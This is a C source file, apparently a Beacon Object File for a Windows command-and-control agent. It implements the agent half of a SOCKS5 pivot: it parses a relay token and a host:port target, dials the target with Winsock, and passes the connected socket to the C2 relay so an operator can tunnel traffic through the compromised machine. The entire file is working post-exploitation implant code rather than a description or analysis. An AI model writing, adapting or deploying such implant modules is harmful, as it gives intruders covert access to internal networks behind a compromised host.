/*
 * socks5_windows.c — the agent half of the C2 SOCKS5 pivot for a Windows C
 * agent. The C2 owns the SOCKS5 listener; this BOF resolves and dials the
 * requested target, then hands the connected Winsock handle to the agent's
 * HostRelaySocket primitive, which pumps bytes through the C2 relay stream.
 */

#define WIN32_LEAN_AND_MEAN
#include <stdarg.h>
#include <stdint.h>
#include <stdio.h>
#include <string.h>
#include <windows.h>
#include <winsock2.h>
#include <ws2tcpip.h>

#define CALLBACK_OUTPUT 0x0
#define CALLBACK_ERROR 0x0d
#define SOCKS5_DIAL_TIMEOUT_S 20
#define SOCKS5_RELAY_IDLE_S (15 * 60)
#define ERR_CAP 192

#ifndef DECLSPEC_IMPORT
#define DECLSPEC_IMPORT __declspec(dllimport)
#endif

DECLSPEC_IMPORT void BeaconOutput(int type, const char *data, int len);

/* The host bridge's socket relay takes ownership of the descriptor. */
extern int HostRelaySocket(const char *token, int fd, int idle_seconds, char *err,
                           int err_cap);

DECLSPEC_IMPORT int WSAAPI WS2_32$WSAStartup(WORD version, LPWSADATA data);
DECLSPEC_IMPORT int WSAAPI WS2_32$WSAGetLastError(void);
DECLSPEC_IMPORT SOCKET WSAAPI WS2_32$socket(int family, int type, int protocol);
DECLSPEC_IMPORT int WSAAPI WS2_32$connect(SOCKET s, const struct sockaddr *name,
                                          int namelen);
DECLSPEC_IMPORT int WSAAPI WS2_32$closesocket(SOCKET s);
DECLSPEC_IMPORT int WSAAPI WS2_32$ioctlsocket(SOCKET s, long cmd,
                                              u_long *argp);
DECLSPEC_IMPORT int WSAAPI WS2_32$select(int nfds, fd_set *readfds,
                                         fd_set *writefds, fd_set *exceptfds,
                                         const struct timeval *timeout);
DECLSPEC_IMPORT int WSAAPI WS2_32$__WSAFDIsSet(SOCKET s, fd_set *set);
DECLSPEC_IMPORT int WSAAPI WS2_32$getsockopt(SOCKET s, int level, int optname,
                                             char *optval, int *optlen);
DECLSPEC_IMPORT int WSAAPI WS2_32$getaddrinfo(const char *node,
                                              const char *service,
                                              const struct addrinfo *hints,
                                              struct addrinfo **res);
DECLSPEC_IMPORT void WSAAPI WS2_32$freeaddrinfo(struct addrinfo *res);

typedef struct {
  char *buffer;
  int length;
  int size;
} datap;

static void data_parse(datap *p, char *buffer, int size) {
  if (p == NULL)
    return;
  p->buffer = NULL;
  p->length = 0;
  p->size = 0;
  if (buffer == NULL || size < 4)
    return;
  int body = 0;
  memcpy(&body, buffer, 4);
  int available = size - 4;
  if (body < 0 || body > available)
    body = available;
  p->buffer = buffer + 4;
  p->length = body;
  p->size = body;
}

static char *data_extract(datap *p, int *out_len) {
  if (out_len != NULL)
    *out_len = 0;
  if (p == NULL || p->buffer == NULL || p->length < 4)
    return NULL;
  int n = 0;
  memcpy(&n, p->buffer, 4);
  p->buffer += 4;
  p->length -= 4;
  if (n < 0 || n > p->length)
    return NULL;
  char *out = p->buffer;
  p->buffer += n;
  p->length -= n;
  if (out_len != NULL)
    *out_len = n;
  return out;
}

static void print_line(int type, const char *fmt, ...) {
  char buf[512];
  va_list ap;
  va_start(ap, fmt);
  int n = vsnprintf(buf, sizeof(buf), fmt, ap);
  va_end(ap);
  if (n > 0) {
    if ((size_t)n >= sizeof(buf))
      n = (int)sizeof(buf) - 1;
    BeaconOutput(type, buf, n);
  }
}

static int split_target(const char *target, char *host, size_t host_cap,
                        char *port, size_t port_cap) {
  if (target == NULL || host == NULL || port == NULL || host_cap == 0 ||
      port_cap == 0)
    return -1;
  const char *h = target;
  size_t hlen = 0;
  const char *p = NULL;
  if (target[0] == '[') {
    const char *close_b = strchr(target, ']');
    if (close_b == NULL || close_b == target + 1 || close_b[1] != ':')
      return -1;
    h = target + 1;
    hlen = (size_t)(close_b - h);
    p = close_b + 2;
  } else {
    const char *colon = strrchr(target, ':');
    if (colon == NULL || colon == target)
      return -1;
    hlen = (size_t)(colon - target);
    p = colon + 1;
  }
  if (hlen == 0 || hlen >= host_cap)
    return -1;
  size_t plen = strlen(p);
  if (plen == 0 || plen >= port_cap)
    return -1;
  long value = 0;
  for (size_t i = 0; i < plen; i++) {
    if (p[i] < '0' || p[i] > '9')
      return -1;
    value = value * 10 + (p[i] - '0');
    if (value > 65535)
      return -1;
  }
  if (value < 1)
    return -1;
  memcpy(host, h, hlen);
  host[hlen] = '\0';
  memcpy(port, p, plen + 1);
  return 0;
}

static SOCKET dial(const char *host, const char *port, char *err, int err_cap) {
  struct addrinfo hints;
  memset(&hints, 0, sizeof(hints));
  hints.ai_family = AF_UNSPEC;
  hints.ai_socktype = SOCK_STREAM;
  struct addrinfo *res = NULL;
  int gai = WS2_32$getaddrinfo(host, port, &hints, &res);
  if (gai != 0) {
    snprintf(err, (size_t)err_cap, "cannot resolve %s: %d", host, gai);
    return INVALID_SOCKET;
  }

  SOCKET found = INVALID_SOCKET;
  for (struct addrinfo *ai = res; ai != NULL; ai = ai->ai_next) {
    SOCKET s = WS2_32$socket(ai->ai_family, ai->ai_socktype, ai->ai_protocol);
    if (s == INVALID_SOCKET)
      continue;
    u_long nonblock = 1;
    if (WS2_32$ioctlsocket(s, FIONBIO, &nonblock) == SOCKET_ERROR) {
      WS2_32$closesocket(s);
      continue;
    }
    int rc = WS2_32$connect(s, ai->ai_addr, (int)ai->ai_addrlen);
    if (rc == SOCKET_ERROR) {
      int werr = WS2_32$WSAGetLastError();
      if (werr != WSAEWOULDBLOCK && werr != WSAEINPROGRESS) {
        WS2_32$closesocket(s);
        continue;
      }
      fd_set wr;
      FD_ZERO(&wr);
      FD_SET(s, &wr);
      struct timeval tv;
      tv.tv_sec = SOCKS5_DIAL_TIMEOUT_S;
      tv.tv_usec = 0;
      int ready = WS2_32$select(0, NULL, &wr, NULL, &tv);
      if (ready <= 0 || !WS2_32$__WSAFDIsSet(s, &wr)) {
        WS2_32$closesocket(s);
        continue;
      }
      int so_err = 0;
      int so_len = (int)sizeof(so_err);
      if (WS2_32$getsockopt(s, SOL_SOCKET, SO_ERROR, (char *)&so_err,
                            &so_len) != 0 ||
          so_err != 0) {
        WS2_32$closesocket(s);
        continue;
      }
    }
    nonblock = 0;
    if (WS2_32$ioctlsocket(s, FIONBIO, &nonblock) == SOCKET_ERROR) {
      WS2_32$closesocket(s);
      continue;
    }
    found = s;
    break;
  }
  WS2_32$freeaddrinfo(res);
  if (found == INVALID_SOCKET)
    snprintf(err, (size_t)err_cap, "cannot connect to %s:%s", host, port);
  return found;
}

void go(char *args, int len) {
  datap parser;
  data_parse(&parser, args, len);
  int token_len = 0, target_len = 0;
  char *token = data_extract(&parser, &token_len);
  char *target = data_extract(&parser, &target_len);
  if (token == NULL || token_len <= 0 ||
      memchr(token, '\0', (size_t)token_len) == NULL ||
      token[0] == '\0') {
    print_line(CALLBACK_ERROR, "socks5: missing proxy stream token");
    return;
  }
  if (target == NULL || target_len <= 0 ||
      memchr(target, '\0', (size_t)target_len) == NULL ||
      target[0] == '\0') {
    print_line(CALLBACK_ERROR, "socks5: missing target");
    return;
  }

  WSADATA wsa;
  if (WS2_32$WSAStartup(MAKEWORD(2, 2), &wsa) != 0) {
    print_line(CALLBACK_ERROR, "socks5: Winsock initialization failed");
    return;
  }

  char host[256];
  char port[16];
  if (split_target(target, host, sizeof(host), port, sizeof(port)) != 0) {
    print_line(CALLBACK_ERROR, "socks5: invalid target %s", target);
    return;
  }

  char err[ERR_CAP] = {0};
  SOCKET sock = dial(host, port, err, (int)sizeof(err));
  if (sock == INVALID_SOCKET) {
    print_line(CALLBACK_ERROR, "socks5: %s",
               err[0] != '\0' ? err : "dial failed");
    return;
  }

  int fd = (int)(uintptr_t)sock;
  int rc = HostRelaySocket(token, fd, SOCKS5_RELAY_IDLE_S, err,
                           (int)sizeof(err));
  if (rc != 0) {
    print_line(CALLBACK_ERROR, "socks5: %s",
               err[0] != '\0' ? err : "relay failed");
    return;
  }
  print_line(CALLBACK_OUTPUT, "socks5: relay started");
}
